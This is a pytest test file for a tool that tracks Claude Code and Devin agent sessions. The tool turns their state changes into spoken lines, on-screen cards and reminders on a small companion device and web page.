import asyncio
import hmac
import json
import os
import time
import wave
from contextlib import ExitStack
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from cache_watch import CacheBeep, cache_left
from commands import Commands
from device_link import FRAME_BYTES, board_footer, board_usage, device_state, speak_header
from devin import SessionInfo
from server import valid_message  # the repo's own protocol validator
from watch import Watcher
from watch_serve import create_watch_app
from watch_sources import EYES, ClaudeHooks, DemoDevin, DevinPoller, TranscriptTitles, condense, nickname, question_in

SECRET = "test-secret-0123456789"


class Rig:
    def __init__(self, **kwargs):
        self.now = 1000.0
        self.today = "mon"
        self.states: list[dict] = []
        self.said: list[tuple[str, bool]] = []
        self.watcher = Watcher(self._state, self._say, clock=lambda: self.now, day=lambda _ts: self.today, **kwargs)

    async def _state(self, snapshot):
        self.states.append(snapshot)

    async def _say(self, text, alert):
        self.said.append((text, alert))


def run(scenario):
    asyncio.run(scenario())


def ambient(snapshot):
    """The snapshot as it reads once the short-lived card has gone."""
    return {**snapshot, "card": None}


def transcript(path, *titles, filler=0):
    lines = [json.dumps({"type": "user", "message": {"role": "user", "content": "x" * 50}})] * filler
    lines += [json.dumps({"type": "ai-title", "aiTitle": t, "sessionId": "s"}) for t in titles]
    path.write_text("\n".join(lines) + "\n")
    return str(path)


# Watcher


def test_transitions_announce_once_and_mood_follows_the_most_urgent_session():
    async def scenario():
        rig = Rig()
        w = rig.watcher
        await w.update("claude", "a", name="app", state="working")
        await w.update("claude", "b", name="docs", state="working")
        assert rig.said == [] and rig.states[-1]["mood"] == "working" and rig.states[-1]["caption"] == "2 working"
        await w.update("claude", "a", name="app", state="finished")
        assert rig.said == [("Claude Code finished app.", False)]
        await w.update("claude", "b", name="docs", state="waiting", detail="Permission to use Bash")
        assert len(rig.said) == 1  # its card and line wait while app's card is up
        await w.card_away(rig.states[-1]["card"]["id"])
        assert rig.said[-1] == ("Claude Code needs you on docs. Permission to use Bash.", True)
        snap = rig.states[-1]
        assert snap["mood"] == "waiting" and snap["caption"] == "1 needs you" and snap["stage"] == 1
        assert [(s["id"], s["agent"]) for s in snap["sessions"]] == [("claude:b", "Claude Code"), ("claude:a", "Claude Code")]
        said, states = len(rig.said), len(rig.states)
        await w.update("claude", "b", name="docs", state="waiting", detail="Permission to use Bash")
        assert (len(rig.said), len(rig.states)) == (said, states)

    run(scenario)


def test_each_change_shows_a_card_for_a_few_seconds_then_the_screen_goes_back():
    async def scenario():
        rig = Rig(card_seconds=0.05)
        w = rig.watcher
        await w.update("claude", "a", name="Busy Beaver firmware review and notes", state="working")
        assert rig.states[-1]["card"] is None
        await w.update("claude", "a", name="Busy Beaver firmware review and notes", state="finished")
        card = rig.states[-1]["card"]
        assert card == {
            "id": card["id"], "key": "claude:a", "agent": "Claude Code", "title": "Busy Beaver firmware review and notes",
            "state": "finished", "status": "finished", "where": "busy",
        }
        await asyncio.sleep(0.1)
        assert rig.states[-1]["card"] is None and rig.states[-1]["caption"] == "All done"
        await w.update("devin", "q", name="sso", state="waiting", detail="A or B?")
        await w.update("devin", "q", name="sso", state="error", detail="It ran out of credits")
        assert rig.states[-1]["card"]["status"] == "hit an error"
        await asyncio.sleep(0.03)
        assert rig.states[-1]["card"]["status"] == "hit an error"  # the first card's timer must not end the second
        await asyncio.sleep(0.05)
        assert rig.states[-1]["card"] is None

    run(scenario)


def test_cards_wait_their_turn_in_order_and_one_whose_chat_moved_on_goes():
    async def scenario():
        rig = Rig(card_seconds=0.05)
        w = rig.watcher
        for sid in "abcd":
            await w.update("claude", sid, name=sid, state="working")
        await w.update("claude", "a", name="a", state="finished")
        await w.update("claude", "b", name="b", state="finished")
        await w.update("claude", "c", name="c", state="waiting", detail="Commit?")
        assert rig.states[-1]["card"]["title"] == "a" and rig.said == [("Claude Code finished a.", False)]
        await asyncio.sleep(0.07)
        assert rig.states[-1]["card"]["title"] == "b" and rig.said[-1] == ("Claude Code finished b.", False)
        await w.update("claude", "b", name="b", state="working")  # b moved on: its card goes, c's comes up
        assert rig.states[-1]["card"]["title"] == "c" and rig.said[-1] == ("Claude Code needs you on c. Commit?", True)
        await w.update("claude", "d", name="d", state="finished")
        await w.update("claude", "d", name="d", state="working")  # d moved on before its turn: never shown
        await asyncio.sleep(0.07)
        assert rig.states[-1]["card"] is None and len(rig.said) == 3

    run(scenario)


def test_a_timer_and_a_touch_for_the_same_card_move_on_once():
    async def scenario():
        rig = Rig(card_seconds=60)
        w = rig.watcher
        for sid in "abc":
            await w.update("claude", sid, name=sid, state="working")
            await w.update("claude", sid, name=sid, state="finished")
        first = rig.states[-1]["card"]["id"]
        w._expire_card(first)  # a's time is up: its advance is on its way, and a touch puts a away too
        await w.card_away(first)
        await asyncio.gather(*w._tasks)
        assert rig.states[-1]["card"]["title"] == "b"

    run(scenario)


def test_a_beaver_in_the_middle_of_something_holds_new_cards_and_their_lines_back():
    async def scenario():
        rig = Rig(card_seconds=0.05)
        w = rig.watcher
        held = [True]
        w.held = lambda: held[0]
        await w.update("claude", "a", name="a", state="working")
        await w.update("claude", "a", name="a", state="finished")
        assert rig.states[-1]["card"] is None and not rig.said
        assert rig.states[-1]["sessions"][0]["state"] == "finished"  # the row changes at once
        await asyncio.sleep(0.07)
        assert not rig.said  # held: not even its time runs out
        held[0] = False
        await w.release_cards()
        assert rig.states[-1]["card"]["title"] == "a" and rig.said == [("Claude Code finished a.", False)]

    run(scenario)


def test_a_line_that_fails_to_play_never_leaves_its_card_up_for_good():
    async def scenario():
        said = []

        async def on_say(text, alert):
            said.append(text)
            if len(said) == 1:
                raise OSError("speech failed")

        states = []

        async def on_state(snapshot):
            states.append(snapshot)

        w = Watcher(on_state, on_say, card_seconds=0.03)
        for sid in "ab":
            await w.update("claude", sid, name=sid, state="working")
        with pytest.raises(OSError):
            await w.update("claude", "a", name="a", state="finished")
        await w.update("claude", "b", name="b", state="finished")
        await asyncio.sleep(0.05)
        assert states[-1]["card"]["title"] == "b" and said[-1] == "Claude Code finished b."

    run(scenario)


def test_first_sight_announces_waiting_but_not_finished_and_a_fresh_question_is_said_again():
    async def scenario():
        rig = Rig()
        await rig.watcher.update("devin", "old", name="old", state="finished")
        await rig.watcher.update("devin", "q", name="sso", state="waiting", detail="A or B?")
        assert rig.said == [("Devin needs you on sso. A or B?", True)]
        rig.now += 30
        await rig.watcher.update("devin", "q", name="sso", state="waiting", detail="And C?", fresh=True)
        assert rig.said[-1] == ("Devin needs you on sso. And C?", True)
        assert rig.states[-1]["sessions"][0]["since"] == 1030.0

    run(scenario)


def test_tick_expires_sessions_and_caps_what_is_shown():
    async def scenario():
        rig = Rig(max_shown=2, finished_ttl=60, stale_ttl=600)
        for sid in "abc":
            await rig.watcher.update("claude", sid, name=sid, state="working")
        assert len(rig.states[-1]["sessions"]) == 2 and rig.states[-1]["hidden"] == 1
        await rig.watcher.update("claude", "a", name="a", state="finished")
        rig.now += 61
        await rig.watcher.tick()
        assert rig.watcher.state_of("claude", "a") is None and rig.watcher.state_of("claude", "b") == "working"
        rig.now += 601
        await rig.watcher.tick()
        assert rig.states[-1]["sessions"] == [] and rig.states[-1]["mood"] == "idle"

    run(scenario)


def test_a_wait_is_spoken_once_reminded_once_and_a_swipe_down_quiets_it():
    async def scenario():
        rig = Rig()
        w = rig.watcher
        await w.update("devin", "q", name="sso", state="waiting")
        rig.now += 121
        await w.tick()
        assert len(rig.said) == 1 and rig.states[-1]["stage"] == 2  # the screen grows impatient, the voice does not
        rig.now += 180
        await w.tick()
        assert rig.said[-1] == ("Devin is still waiting on sso.", True)  # one reminder after five minutes
        rig.now += 600
        await w.tick()
        assert len(rig.said) == 2 and rig.states[-1]["stage"] == 3  # never again
        await w.update("devin", "q", name="sso", state="working")
        assert w.kept_waiting() == 901 and rig.states[-1]["stage"] == 0
        await w.update("devin", "q", name="sso", state="waiting")
        await w.dismiss()  # swipe down on the beaver
        rig.now += 400
        await w.tick()
        assert len(rig.said) == 3  # the new wait was announced, its reminder was swiped away
        await w.update("devin", "q", name="sso", state="working")
        rig.today = "tue"
        await w.tick()
        assert w.kept_waiting() == 0

    run(scenario)


def test_brief_covers_what_happened_since_the_last_one_and_tap_repeats_only_recent_speech():
    async def scenario():
        rig = Rig()
        w = rig.watcher
        await w.brief()
        assert rig.said[-1] == ("Nothing new, and nothing is running.", False)
        await w.update("claude", "a", name="app", state="working")
        await w.update("claude", "a", name="app", state="finished")
        await w.update("claude", "b", name="docs", state="working")
        await w.update("devin", "q", name="sso", state="waiting")
        rig.now += 90
        await w.brief()
        assert rig.said[-1][0] == (
            "Since your last check: 1 finished, 1 still working, 1 waiting on you. Agents worked 1 minute today. Agents waited on you 1 minute today."
        )
        rig.now += 10
        await w.tap()
        assert rig.said[-1][0].startswith("Since your last check: 1 finished")
        rig.now += 200
        await w.tap()
        assert rig.said[-1][0].startswith("Since your last check: 1 still working, 1 waiting on you.")

    run(scenario)


# Claude Code


def test_claude_hooks_map_events_to_states():
    async def scenario():
        rig = Rig()
        hooks = ClaudeHooks(rig.watcher, None)
        base = {"session_id": "s1", "cwd": "/Users/me/code/webapp"}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit", "prompt": "secret words"})
        snap = rig.states[-1]["sessions"][0]
        assert (snap["name"], snap["tag"], snap["state"]) == ("webapp", "WEBAPP", "working")
        await hooks.handle({**base, "hook_event_name": "Notification", "message": "Claude needs your permission to use Bash"})
        assert rig.said[-1] == ("Claude Code needs you on webapp. Permission to use Bash.", True)
        await hooks.handle({**base, "hook_event_name": "PostToolUse", "tool_name": "Bash"})
        assert rig.watcher.state_of("claude", "s1") == "working"
        said = len(rig.said)
        await hooks.handle({**base, "hook_event_name": "PermissionRequest", "tool_name": "Bash"})
        await hooks.handle({**base, "hook_event_name": "Notification", "message": "Claude needs your permission to use Bash"})
        assert rig.said[said:] == [("Claude Code needs you on webapp. Permission to use Bash.", True)]
        await hooks.handle({**base, "hook_event_name": "PostToolUse", "tool_name": "Bash"})
        await hooks.handle({**base, "hook_event_name": "Stop", "last_assistant_message": "Done. The tests pass."})
        assert rig.said[-1] == ("Claude Code finished webapp.", False)
        said = len(rig.said)
        await hooks.handle({**base, "hook_event_name": "Notification", "message": "Claude is waiting for your input"})
        assert rig.watcher.state_of("claude", "s1") == "finished" and len(rig.said) == said
        await hooks.handle({**base, "session_id": "s2", "hook_event_name": "UserPromptSubmit"})
        assert rig.watcher.names("claude")["s2"] == "webapp 2"
        await hooks.handle({**base, "hook_event_name": "SessionEnd"})
        assert rig.watcher.state_of("claude", "s1") is None
        await hooks.handle({"hook_event_name": "Stop"})
        await hooks.handle({**base, "session_id": "s3", "hook_event_name": "SubagentStop"})
        assert rig.watcher.state_of("claude", "s3") is None

    run(scenario)


def test_a_turn_that_ends_on_a_question_needs_you_and_the_idle_reminder_does_not_hide_it():
    async def scenario():
        rig = Rig()
        hooks = ClaudeHooks(rig.watcher, None)
        base = {"session_id": "s1", "cwd": "/Users/me/code/app"}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        reply = "I fixed the redirect and added a test.\n\nShould I also commit the changes?"
        await hooks.handle({**base, "hook_event_name": "Stop", "last_assistant_message": reply})
        assert rig.watcher.state_of("claude", "s1") == "waiting"
        assert rig.said[-1] == ("Claude Code needs you on app. I fixed the redirect and added a test. Should I also commit the changes?", True)
        assert rig.states[-1]["card"]["status"] == "needs input"
        await hooks.handle({**base, "hook_event_name": "Notification", "message": "Claude is waiting for your input"})
        assert rig.watcher.state_of("claude", "s1") == "waiting"
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        assert rig.watcher.state_of("claude", "s1") == "working"

    run(scenario)


@pytest.mark.parametrize("kind", ["subagent", "workflow", "monitor"])
def test_claude_stop_with_background_work_stays_quiet_until_the_chat_finishes(tmp_path, kind):
    async def scenario():
        chimes, calls = [], []

        async def chime(state):
            chimes.append(state)

        async def suggest(*args):
            calls.append(args)

        rig = Rig(on_chime=chime, suggest=suggest)
        watcher = rig.watcher
        await watcher.set_sound("chime")
        hooks = ClaudeHooks(watcher, tmp_path)
        path = tmp_path / "s.jsonl"
        base = {"session_id": "s", "cwd": "/tmp/app", "transcript_path": str(path)}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        _claude_record(path, rig.now, "assistant", message={"stop_reason": "end_turn"})
        await hooks.handle({**base, "hook_event_name": "Stop",
                            "last_assistant_message": "I'll come back with the plan once Astra reports.",
                            "background_tasks": [{"type": "shell", "status": "running"},
                                                 {"type": kind, "status": "running", "id": "a"}]})
        await hooks.handle({**base, "hook_event_name": "Notification", "message": "Claude is waiting for your input"})
        rig.now += 30
        await hooks.reconcile()
        await asyncio.gather(*watcher._tasks)
        assert watcher.state_of("claude", "s") == "working"
        assert not calls and not rig.said and not chimes and not any(s["card"] for s in rig.states)
        await hooks.handle({**base, "hook_event_name": "Stop", "last_assistant_message": "Here is the plan."})
        await asyncio.gather(*watcher._tasks)
        assert watcher.state_of("claude", "s") == "finished" and chimes == ["finished"]
        assert len(calls) == 1

    run(scenario)


@pytest.mark.parametrize("tasks", [
    [{"type": "shell", "status": "running"}],
    [{"type": "subagent", "status": "finished"}, {"type": "monitor", "status": "completed"},
     {"type": "workflow", "status": "failed"}, {"type": "subagent", "status": "killed"}],
])
def test_claude_stop_with_only_shells_or_ended_tasks_announces_as_usual(tasks):
    async def scenario():
        rig = Rig()
        hooks = ClaudeHooks(rig.watcher, None)
        base = {"session_id": "s", "cwd": "/tmp/app"}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        await hooks.handle({**base, "hook_event_name": "Stop", "background_tasks": tasks,
                            "last_assistant_message": "Tests passed."})
        assert rig.states[-1]["card"]["state"] == "finished"
        assert rig.said == [("Claude Code finished app.", False)]

    run(scenario)


def test_background_work_keeps_a_status_stop_quiet_but_a_question_still_reaches_you(monkeypatch):
    """Sol, Dec 15: a turn that ends on a question needs you even while a workflow runs; a status update does not."""
    app = create_watch_app(SECRET, usage_file=None)
    headers = {"X-Beaver-Token": SECRET}
    running = [{"type": "workflow", "status": "running"}]
    status = {"session_id": "s", "hook_event_name": "Stop", "background_tasks": running,
              "last_assistant_message": "I'll come back once the review reports."}

    async def unexpected_choice(card):
        pytest.fail("a status update opened a card")

    with TestClient(app) as client:
        monkeypatch.setattr(app.state.device, "choice", unexpected_choice)
        response = client.post("/hook/claude/stop", json=status, headers=headers)
        assert response.status_code == 200 and not response.content
        assert app.state.watcher.state_of("claude", "s") == "working"
        assert app.state.watcher.snapshot()["card"] is None
        monkeypatch.undo()
        question = {**status, "session_id": "q", "last_assistant_message": "Should I continue?"}
        client.post("/hook/claude", json={**question, "hook_event_name": "Stop"}, headers=headers)
        assert app.state.watcher.state_of("claude", "q") == "waiting"


def test_question_in_reads_only_the_closing_question():
    assert question_in("All done.\n\n**Should I keep going from here?**") == "Should I keep going from here?"
    assert question_in("Two options. Should I use A or B?") == "Should I use A or B?"
    assert question_in("- Should I merge PR 12?") == "Should I merge PR 12?"
    # Dec 2: notes after the question in the same closing paragraph still make it a question for you
    assert question_in("Ready.\n\nMay I push the branch? I open the PR only with your ok.\nThe banners are still in progress.") \
        == "May I push the branch?"
    assert question_in("Is it A? I went with A.\n\nDone, the tests pass.") == ""
    assert question_in("Here is the fix:\n\n```\nok = x?\n```") == ""
    assert question_in("Why does this fail? " + "Because " * 40 + "of the cache?") == EYES
    assert question_in(None) == "" and question_in("") == ""


def test_sessions_are_named_by_their_tab_title_from_the_transcript(tmp_path):
    async def scenario():
        rig = Rig()
        root = tmp_path / "projects"
        (root / "p").mkdir(parents=True)
        path = transcript(root / "p" / "s1.jsonl", "Busy beaver", "Busy Beaver firmware review and notes")
        hooks = ClaudeHooks(rig.watcher, root)
        base = {"session_id": "s1", "cwd": "/Users/me/code/webapp", "transcript_path": path}
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        await hooks.handle({**base, "hook_event_name": "Stop", "last_assistant_message": "Done."})
        assert rig.said[-1] == ("Claude Code finished Busy Beaver firmware review and notes.", False)
        assert rig.states[-1]["sessions"][0]["tag"] == "WEBAPP"
        transcript(root / "p" / "s1.jsonl", "Busy Beaver firmware review and notes", "Busy Beaver finished card")
        await hooks.handle({**base, "hook_event_name": "UserPromptSubmit"})
        assert rig.watcher.names("claude") == {"s1": "Busy Beaver finished card"}
        outside = transcript(tmp_path / "elsewhere.jsonl", "Should not be read")
        await hooks.handle({**base, "session_id": "s2", "transcript_path": outside, "hook_event_name": "UserPromptSubmit"})
        assert rig.watcher.names("claude")["s2"] == "webapp"

    run(scenario)


def test_a_chat_you_renamed_goes_by_your_name_even_as_claude_retitles_it(tmp_path):
    path = tmp_path / "s.jsonl"
    lines = [{"type": "ai-title", "aiTitle": "Fix the flaky checkout test"},
             {"type": "custom-title", "customTitle": "Checkout fixes"},
             {"type": "ai-title", "aiTitle": "Retry the payment webhook"}]
    path.write_text("".join(json.dumps(line) + "\n" for line in lines))
    assert TranscriptTitles(tmp_path).read(str(path)) == "Checkout fixes"
    assert TranscriptTitles(tmp_path).read(transcript(tmp_path / "plain.jsonl", "Review the login flow")) == "Review the login flow"


def test_transcript_titles_find_the_title_at_either_end_of_a_long_file_and_trim_long_ones(tmp_path):
    titles = TranscriptTitles(tmp_path)
    big = tmp_path / "big.jsonl"
    big.write_text(json.dumps({"type": "ai-title", "aiTitle": "Only at the top"}) + "\n" + ("y" * 1000 + "\n") * 700)
    assert titles.read(str(big)) == "Only at the top"
    long = transcript(tmp_path / "long.jsonl", "A very long title " * 6)
    assert titles.read(long).endswith("...") and len(titles.read(long)) == 60
    assert titles.read(str(tmp_path / "missing.jsonl")) == "" and titles.read(str(tmp_path / "x.txt")) == ""
    assert titles.read(None) == "" and TranscriptTitles(None).read(long) == ""


# Devin


def _session(sid, title, detail, *, tags=("beaver",), pr=None, status="running", updated=0):
    return SessionInfo(
        session_id=sid, devin_id=f"devin-{sid}", url="", title=title, status=status, status_detail=detail,
        tags=list(tags), pull_requests=[{"pr_url": f"https://github.com/a/b/pull/{pr}"}] if pr else [],
        created_at=0, updated_at=updated,
    )


class FakeDevin:
    def __init__(self):
        self.sessions: list[SessionInfo] = []
        self.message: dict | None = None
        self.sent: list[tuple[str, str]] = []
        self.created: list[tuple[str, list]] = []
        self.fail = False

    async def list_sessions(self, first: int = 100):
        return self.sessions

    async def latest_devin_message(self, session_id):
        return self.message

    async def send_message(self, session_id, text):
        if self.fail:
            raise RuntimeError("down")
        self.sent.append((session_id, text))
        return {}

    async def create_session(self, prompt, title=None, tags=None, max_acu_limit=None):
        if self.fail:
            raise RuntimeError("down")
        self.created.append((prompt, tags))


def test_devin_poller_says_the_question_announces_the_pr_and_waits_for_activity_after_expiry():
    async def scenario():
        rig = Rig(finished_ttl=60)
        devin = FakeDevin()
        poller = DevinPoller(rig.watcher, devin)
        devin.sessions = [
            _session("a", "Fix the flaky checkout test", "working"),
            _session("x", "Untagged work", "working", tags=()),
        ]
        await poller.poll_once()
        assert rig.watcher.names("devin") == {"a": "flaky checkout", "x": "Untagged work"}
        devin.sessions[0] = _session("a", "Fix the flaky checkout test", "waiting_for_user")
        devin.message = {"event_id": "e1", "message": "Mock the client, or raise the timeout?  Which do you want? More text."}
        await poller.poll_once()
        assert rig.said[-1] == (
            "Devin needs you on flaky checkout. Mock the client, or raise the timeout? Which do you want?", True,
        )
        said = len(rig.said)
        await poller.poll_once()
        assert len(rig.said) == said
        devin.message = {"event_id": "e2", "message": "x" * 500}
        await poller.poll_once()
        assert rig.said[-1] == (f"Devin needs you on flaky checkout. {EYES}", True)
        devin.sessions[0] = _session("a", "Fix the flaky checkout test", "finished", pr=483)
        await poller.poll_once()
        assert rig.said[-1] == ("Devin finished flaky checkout. PR 483 is open.", False)
        rig.now += 61
        await rig.watcher.tick()
        await poller.poll_once()
        await poller.poll_once()
        assert rig.watcher.names("devin") == {"x": "Untagged work"}
        devin.sessions[0] = _session("a", "Fix the flaky checkout test", "working")
        await poller.poll_once()
        assert rig.watcher.state_of("devin", "a") == "working"
        devin.sessions = []
        await poller.poll_once()

    run(scenario)


@pytest.mark.parametrize("reason", ["inactivity", "user_request"])
def test_a_devin_session_put_to_sleep_while_it_waits_on_you_still_needs_you(reason):
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        poller = DevinPoller(rig.watcher, devin)
        devin.sessions = [_session("a", "Fix the flaky checkout test", "waiting_for_user")]
        devin.message = {"event_id": "e1", "message": "Mock the client, or raise the timeout?"}
        await poller.poll_once()
        said = list(rig.said)
        devin.message = None  # a session at rest answers no message read
        devin.sessions = [_session("a", "Fix the flaky checkout test", reason, status="suspended")]
        rig.now += 300
        await poller.poll_once()
        row = rig.watcher.session("devin", "a")
        assert (row.state, row.detail) == ("waiting", "Mock the client, or raise the timeout?")
        assert rig.said == said and row.seen == rig.now  # nothing said, and the row is kept alive
        devin.sessions = [_session("a", "Fix the flaky checkout test", "working")]  # your reply woke it
        await poller.poll_once()
        assert rig.watcher.state_of("devin", "a") == "working"

    run(scenario)


def test_a_working_devin_session_put_to_sleep_ends_without_a_word():
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        poller = DevinPoller(rig.watcher, devin)
        devin.sessions = [_session("a", "Fix the flaky checkout test", "working")]
        await poller.poll_once()
        devin.sessions = [_session("a", "Fix the flaky checkout test", "inactivity", status="suspended")]
        await poller.poll_once()
        assert rig.watcher.state_of("devin", "a") == "finished" and rig.said == []

    run(scenario)


def test_devin_poller_includes_active_sessions_on_later_pages_and_reports_errors():
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        devin.sessions = [
            _session("old", "Add the audit log", "working", tags=(), updated=1),
            _session("new", "Update the API docs", "working", tags=(), updated=9),
            _session("done", "Remove dead code", "finished", tags=(), updated=10),
        ]
        pages = []

        async def page(*, after):
            pages.append(after)
            if after is None:
                return [*devin.sessions[:1], *[_session(str(i), f"Chat {i}", "working") for i in range(4)]], "2", True
            assert after == "2"
            return devin.sessions[1:], None, False

        devin.session_page = page
        poller = DevinPoller(rig.watcher, devin)
        await poller.poll_once()
        assert set(rig.watcher.names("devin")) == {"old", "new", "0", "1", "2", "3"}
        assert rig.watcher.snapshot()["hidden"] == 2
        assert len(rig.watcher.snapshot(include_hidden=True)["sessions"]) == 6
        assert pages == [None, "2"]
        devin.sessions[1] = _session("new", "Update the API docs", "out_of_credits", tags=(), status="suspended")
        rig.now += 3
        await poller.poll_once()
        assert pages == [None, "2", None] and rig.watcher.state_of("devin", "new") == "working"
        rig.now += poller.DEEP_POLL_SECONDS
        await poller.poll_once()
        assert rig.said[-1] == ("Devin hit an error on API docs. Its session ran out of credits.", True)

    run(scenario)


@pytest.mark.parametrize("detail, state", [
    ("inactivity", "finished"), ("user_request", "finished"), ("out_of_credits", "error"), (None, "error"),
])
def test_a_devin_session_put_to_sleep_is_at_rest_not_an_error(detail, state):
    from devin import map_state
    assert map_state("suspended", detail) == state


def test_devin_poller_caps_page_walks_and_honors_retry_after(monkeypatch):
    import httpx
    from devin_usage import MAX_PAGES

    async def scenario():
        rig, devin = Rig(), FakeDevin()
        pages = []

        async def page(*, after):
            pages.append(after)
            return [], str(len(pages)), True

        devin.session_page = page
        poller = DevinPoller(rig.watcher, devin)
        await poller.poll_once()
        await poller.poll_once()
        assert pages == [None, *map(str, range(1, MAX_PAGES)), None]

        async def limited(*, after):
            response = httpx.Response(429, headers={"Retry-After": "17"},
                                      request=httpx.Request("GET", "https://example.invalid/sessions"))
            response.raise_for_status()

        async def sleep(delay):
            assert delay == 17
            raise asyncio.CancelledError

        devin.session_page = limited
        monkeypatch.setattr(asyncio, "sleep", sleep)
        with pytest.raises(asyncio.CancelledError):
            await poller.run()

    run(scenario)


def test_nickname_and_condense():
    assert nickname("Fix the flaky checkout test") == "flaky checkout"
    assert nickname("Add SSO login to the billing dashboard") == "SSO login"
    assert nickname("") == "untitled"
    assert condense("One.  Two?\nThree.") == "One. Two?"
    assert condense("see ```code```") == EYES and condense("") == ""


def test_demo_devin_waits_for_an_answer_then_finishes():
    async def scenario():
        demo = DemoDevin()
        sessions = {s.session_id: s.state for s in await demo.list_sessions()}
        assert sessions == {"demo-sso": "working", "demo-test": "working"}
        demo._t0 -= 30
        sessions = {s.session_id: s.state for s in await demo.list_sessions()}
        assert sessions == {"demo-sso": "waiting", "demo-test": "finished"}
        assert "Which do you prefer?" in (await demo.latest_devin_message("demo-sso"))["message"]
        await demo.send_message("demo-sso", "extend the provider")
        assert (await demo.list_sessions())[0].state == "working"
        demo._t0 -= 19
        assert (await demo.list_sessions())[0].state == "finished"
        created = await demo.create_session("Write the release notes")
        assert created.title == "Write the release notes" and created.state == "working"

    run(scenario)


# Commands


def test_commands_route_repeat_brief_answer_and_dispatch():
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        commands = Commands(rig.watcher, devin, allow_dispatch=True)
        assert await commands.handle("hello there") == "none"
        assert rig.said[-1][0] == "Nothing is waiting on you."
        await rig.watcher.update("claude", "c", name="app", state="waiting", detail="Permission to use Bash")
        assert await commands.handle("yes go ahead") == "none"
        assert rig.said[-1][0] == "I can't answer Claude Code on app from here yet. Open it on your Mac."
        await rig.watcher.update("claude", "c", name="app", state="working")
        await rig.watcher.update("devin", "q", name="sso", state="waiting", detail="A or B?")
        assert await commands.handle("say that again") == "repeat"
        assert rig.said[-1][0] == "Devin needs you on sso. A or B?"
        assert await commands.handle("what did I miss?") == "brief"
        assert rig.said[-1][0].startswith("So far:")
        assert await commands.handle("go with A and keep the status column as it is today") == "answer"
        assert devin.sent == [("q", "go with A and keep the status column as it is today")]
        assert rig.said[-1][0] == "Sent to Devin on sso."
        assert await commands.handle("New task: fix the flaky checkout test") == "dispatch"
        assert not devin.created and len(devin.sent) == 1
        assert rig.said[-1][0] == "New tasks need voice tasks turned on."
        devin.fail = True
        assert await commands.handle("go with B") == "none"
        assert rig.said[-1][0] == "I could not reach Devin. Nothing was sent."
        assert await commands.handle("   ") == "none"

    run(scenario)


@pytest.mark.parametrize("allow_dispatch", [False, True])
@pytest.mark.parametrize("voice", [None, {"ms": 1500}])
def test_dispatch_never_starts_devin_without_voice_tasks(allow_dispatch, voice):
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        commands = Commands(rig.watcher, devin, allow_dispatch=allow_dispatch)
        assert await commands.handle("new task: fix the login", voice) == "dispatch"
        assert devin.created == [] and rig.said[-1][0] == "New tasks need voice tasks turned on."

    run(scenario)


# Device protocol and the app


def test_device_messages_pass_the_repos_protocol_validator():
    async def scenario():
        rig = Rig()
        w = rig.watcher
        device = lambda s: (device_state(s)["mood"], device_state(s)["caption"])  # noqa: E731
        assert device_state(w.snapshot())["caption"] == "No sessions"
        await w.update("claude", "a", name="app", state="working")
        assert device(rig.states[-1]) == ("thinking", "1 working")
        await w.update("devin", "q", name="sso", state="waiting", tag="SSO")
        assert device(rig.states[-1]) == ("idle", "Devin needs input: sso")
        assert device(ambient(rig.states[-1])) == ("idle", "SSO needs you")
        rig.now += 130
        await w.tick()
        assert device_state(ambient(rig.states[-1]))["caption"] == "SSO waiting 2+ min"
        rig.now += 1
        await w.card_away(rig.states[-1]["card"]["id"])  # sso's card goes, so a's is next
        await w.update("claude", "a", name="Café with Alice", state="finished")
        assert device(rig.states[-1]) == ("idle", "Claude Code finished: Cafe with Alice")
        await w.update("claude", "a", name="app", state="waiting")
        assert device_state(ambient(rig.states[-1]))["caption"] == "2 need you: SSO, APP"
        await w.card_away(rig.states[-1]["card"]["id"])
        await w.update("claude", "e", name="web", state="error")
        assert device(rig.states[-1]) == ("error", "Claude Code hit an error: web")
        for snapshot in rig.states:
            assert valid_message(device_state(snapshot), "server_to_client")
            assert valid_message(device_state(ambient(snapshot)), "server_to_client")
        header = speak_header(7, "Devin’s “SSO” is done — café", True)
        assert header["text"] == "Devin's \"SSO\" is done - cafe" and valid_message(header, "server_to_client")

    run(scenario)


class WavSpeaker:
    """Writes real 16 kHz mono WAVs so the device stream can be checked end to end."""

    def __init__(self, tmp_path):
        self.dir = tmp_path
        self.pcm = b"\x01\x00" * (FRAME_BYTES // 2 + 100)  # one full frame and a short one

    async def synth(self, text):
        name = f"{abs(hash(text)) % 16**16:016x}.wav"
        with wave.open(str(self.dir / name), "wb") as wav:
            wav.setnchannels(1)
            wav.setsampwidth(2)
            wav.setframerate(16_000)
            wav.writeframes(self.pcm)
        return name


def test_app_requires_the_token_and_serves_the_page_and_the_device_stand_in(tmp_path):
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60)
    event = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "UserPromptSubmit"}
    headers = {"X-Beaver-Token": SECRET}
    with TestClient(app) as client:
        assert client.post("/hook/claude", json=event).status_code == 401
        assert client.post("/hook/claude", json=event, headers={"X-Beaver-Token": "wrong"}).status_code == 401
        assert client.get("/tts/0123456789abcdef.wav").status_code == 401
        assert client.post("/hook/claude", content=b"not json", headers=headers).status_code == 400
        for path in ("/", "/watch.js", "/watch.css", "/device", "/app.js", "/style.css", "/logos/claude.png", "/logos/openai.png"):
            assert client.get(path).status_code == 200, path
        with client.websocket_connect(f"/watch/ws?token={SECRET}") as ws:
            assert ws.receive_json()["mood"] == "idle"
            assert client.post("/hook/claude", json=event, headers=headers).status_code == 200
            assert ws.receive_json()["caption"] == "1 working"
            client.post("/hook/claude", json={**event, "hook_event_name": "Stop"}, headers=headers)
            state = ws.receive_json()
            assert state["mood"] == "finished" and state["card"]["title"] == "app"
            speak = ws.receive_json()
            assert (speak["type"], speak["text"]) == ("speak", "Claude Code finished app.")
            assert client.get(speak["audio_url"], headers=headers).content[:4] == b"RIFF"
